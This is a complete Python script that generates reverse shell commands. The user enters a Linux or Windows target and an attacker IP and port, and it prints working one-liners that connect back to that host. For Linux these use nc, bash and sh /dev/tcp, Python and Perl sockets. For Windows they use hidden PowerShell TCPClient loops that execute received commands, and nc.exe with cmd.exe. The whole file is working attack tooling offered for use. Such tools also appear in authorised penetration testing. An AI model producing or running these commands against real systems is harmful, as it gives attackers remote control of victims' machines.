def generate_reverse_shells(ip, port, os_type):
    shells = []
    if os_type == "1":  # Linux
        shells.append(f"nc -e /bin/bash {ip} {port}")
        shells.append(f"bash -i >& /dev/tcp/{ip}/{port} 0>&1")
        shells.append(f"python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/bash\",\"-i\"])'")
        shells.append(f"sh -i >& /dev/tcp/{ip}/{port} 0>&1")
        shells.append(f"perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'")
    elif os_type == "2":  # Windows
        shells.append(f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{ $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i); $sendback = (iex $data 2>&1 | Out-String ); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '; $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2); $stream.Write($sendbyte,0,$sendbyte.Length); $stream.Flush() }}; $client.Close()\"")
        shells.append(f"powershell -c \"$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$buffer = 0..65535|%{{0}};while(($read = $stream.Read($buffer, 0, $buffer.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($buffer,0, $read);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([Text.Encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()\"")
        shells.append(f"nc.exe {ip} {port} -e cmd.exe")
        shells.append(f"powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()\"")
        shells.append(f"cmd.exe /c powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()\"")
    else:
        shells.append("Invalid OS option.")
    return shells

def main():
    print("Select target OS:")
    print("1) Linux")
    print("2) Windows")
    os_type = input("Enter option (1 or 2): ").strip()
    ip = input("Enter attacker IP: ").strip()
    port = input("Enter attacker port: ").strip()
    shells = generate_reverse_shells(ip, port, os_type)
    print("\nReverse shell commands:")
    for i, cmd in enumerate(shells, 1):
        print(f"{i}. {cmd}")

if __name__ == "__main__":
    main()